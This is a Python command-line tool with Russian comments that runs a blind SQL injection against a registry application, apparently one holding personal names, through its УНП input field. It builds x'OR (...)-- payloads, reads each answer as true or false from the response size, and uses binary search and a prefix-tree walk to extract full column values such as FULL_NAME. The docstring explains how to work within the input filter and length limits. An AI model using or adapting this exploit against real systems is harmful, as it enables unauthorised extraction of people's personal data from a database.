"""Агрегатный доступ к данным ЕГРЗ (F-14): слепой канал + блочное чтение.

Слепой канал даёт один бит на запрос (107 B — истина, 153 B — ложь), поэтому
посимвольное чтение ФИО стоит ~163 запроса на запись.  Блочное чтение строится
на агрегатах: счётчики и префиксные проверки отвечают за один запрос сразу о
множестве строк, а обход дерева префиксов читает имя целиком за ~10–20 запросов
вместо 163.

Модули:
    python3 agg.py probe "<условие>"      — одна проба, печатает истина/ложь
    python3 agg.py count "<count-выражение>" <hi>  — двоичный поиск значения
    python3 agg.py prefix "<колонка>" "<префикс>"  — есть ли строки с префиксом
    python3 agg.py walk "<колонка>" "<алфавит>"    — обход дерева префиксов
    python3 agg.py find "<колонка>" "<значение>"   — найти строку по имени

Ограничения канала: значение поля ≤ 99 символов, на условие — 91; фильтр
приложения режет спецсимволы в поле УНП (`%`, `_`, `<`, `>`, `|`, `;`), поэтому
маски LIKE недоступны — сравнение только точное и через BETWEEN.
"""
import os
import sys
import threading
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame, session_request  # noqa: E402

DUMMY = 'Тест Тест Тест'
TABLE = 'REESTRFL_RN'
WRAP = 91  # предел длины условия в поле УНП

_local = threading.local()


def _session():
    conn = getattr(_local, 'conn', None)
    if conn is None:
        _local.conn = None
        _local.conn = session_request
    return _local.conn


def raw_condition(cond, fio=DUMMY, timeout=120, encoding='utf-8', parens=True):
    """Одна проба: True/False по телу ответа (//OK[ против исключения).

    encoding — кодировка тела запроса. Кириллические литералы нужно слать в
    cp1251: база однобайтовая, и в UTF-8 литерал не совпадёт с данными.
    parens — обёртка `x'OR (...)--`; без скобок условие короче на один байт,
    что выигрывает в пределе 99 байт (для условий без верхнего OR).
    """
    payload = ("x'OR (%s)--" % cond) if parens else ("x'OR %s--" % cond)
    if len(payload.encode(encoding)) > 99:
        raise ValueError('поле УНП длиннее 99 байт: %d' % len(payload.encode(encoding)))
    frame = build_frame(fio, payload)
    st, data, elapsed = session_request(frame, timeout=timeout, encoding=encoding)
    ok = b'//OK[' in data
    return ok, len(data), elapsed


def probe(cond, fio=DUMMY, timeout=120):
    ok, n, elapsed = raw_condition(cond, fio, timeout)
    print('%-6s %4d B  %.2fs  %s' % ('ИСТИНА' if ok else 'ложь', n, elapsed, cond[:90]))
    return ok


def count_value(expr, hi, lo=0, timeout=300, verbose=False):
    """Двоичный поиск значения счётчика: условие (expr) BETWEEN lo AND hi."""
    probes = 0
    t0 = time.time()
    while lo < hi:
        mid = (lo + hi + 1) // 2
        cond = '(%s) BETWEEN %d AND %d' % (expr, lo, mid)
        ok, n, elapsed = raw_condition(cond, timeout=timeout)
        probes += 1
        if verbose:
            print('  mid=%-12d %.2fs %s' % (mid, elapsed, 'истина' if ok else 'ложь'),
                  flush=True)
        if ok:
            lo = mid
        else:
            hi = mid - 1
    print('счётчик %s = %d  (проб: %d, %.0f с)' % (expr, lo, probes, time.time() - t0))
    return lo


def prefix_exists(column, prefix, table=TABLE):
    """Есть ли строки, начинающиеся с префикса (один запрос)."""
    cond = "EXISTS(SELECT 1 FROM %s WHERE SUBSTR(%s,1,%d)='%s')" % (
        table, column, len(prefix), prefix)
    ok, n, elapsed = raw_condition(cond)
    print('%-6s %4d B  %.2fs  префикс %r' % ('ИСТИНА' if ok else 'ложь', n, elapsed, prefix))
    return ok


def exact_exists(value, column='FULL_NAME', table=TABLE):
    cond = "EXISTS(SELECT 1 FROM %s WHERE %s='%s')" % (table, column, value)
    ok, n, elapsed = raw_condition(cond)
    print('%-6s %4d B  %.2fs  значение %r' % ('ИСТИНА' if ok else 'ложь', n, elapsed, value))
    return ok


ALPHABET = 'АБВГДЕЖЗИЙКЛМНОПРСТУФХЦЧШЩЪЫЬЭЮЯабвгдежзийклмнопрстуфхцчшщъыьэюя '


def walk(column, alphabet=ALPHABET, table=TABLE, limit=10 ** 9, max_depth=64):
    """Обход дерева префиксов: возвращает все различные значения колонки.

    На каждом узле один запрос «есть ли строки с этим префиксом»; при истине
    узел спускается глубже.  Стоимость — по одному запросу на узел, то есть
    ~длина значения запросов на имя вместо посимвольного чтения.
    """
    found = []
    stack = ['']
    requests = 0
    t0 = time.time()
    while stack:
        prefix = stack.pop()
        cond = "EXISTS(SELECT 1 FROM %s WHERE SUBSTR(%s,1,%d)='%s')" % (
            table, column, len(prefix), prefix) if prefix else \
            "EXISTS(SELECT 1 FROM %s WHERE %s IS NOT NULL)" % (table, column)
        ok, n, elapsed = raw_condition(cond)
        requests += 1
        if not ok:
            continue
        # узел существует: проверяем, не является ли он полным значением
        if prefix:
            exact = "EXISTS(SELECT 1 FROM %s WHERE %s='%s')" % (table, column, prefix)
            eok, en, eel = raw_condition(exact)
            requests += 1
            if eok:
                found.append(prefix)
                if len(found) >= limit:
                    break
        if len(prefix) >= max_depth:
            continue
        for ch in alphabet:
            stack.append(prefix + ch)
    print('найдено значений: %d, запросов: %d, %.0f с' % (len(found), requests,
                                                           time.time() - t0))
    return found


def find_value(column, target, table=TABLE):
    """Ищет значение по префиксу: спуск по дереву до полного совпадения."""
    prefix = ''
    for depth in range(1, 64):
        candidates = []
        for ch in ALPHABET:
            cand = prefix + ch
            cond = "EXISTS(SELECT 1 FROM %s WHERE SUBSTR(%s,1,%d)='%s')" % (
                table, column, len(cand), cand)
            ok, n, elapsed = raw_condition(cond)
            if ok:
                candidates.append(cand)
        if not candidates:
            break
        if len(candidates) == 1:
            prefix = candidates[0]
        else:
            prefix = candidates[0]
        cond = "EXISTS(SELECT 1 FROM %s WHERE %s='%s')" % (table, column, prefix)
        ok, n, elapsed = raw_condition(cond)
        if ok:
            print('найдено: %s' % prefix)
            return prefix
    return None


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        return
    cmd = sys.argv[1]
    if cmd == 'probe':
        probe(sys.argv[2])
    elif cmd == 'count':
        hi = int(sys.argv[3]) if len(sys.argv) > 3 else 1 << 24
        count_value(sys.argv[2], hi, verbose=True)
    elif cmd == 'prefix':
        prefix_exists(sys.argv[2], sys.argv[3])
    elif cmd == 'exact':
        exact_exists(sys.argv[2])
    elif cmd == 'walk':
        walk(sys.argv[2])
    elif cmd == 'find':
        print(find_value(sys.argv[2], sys.argv[3]))
    else:
        print(__doc__)


if __name__ == '__main__':
    main()
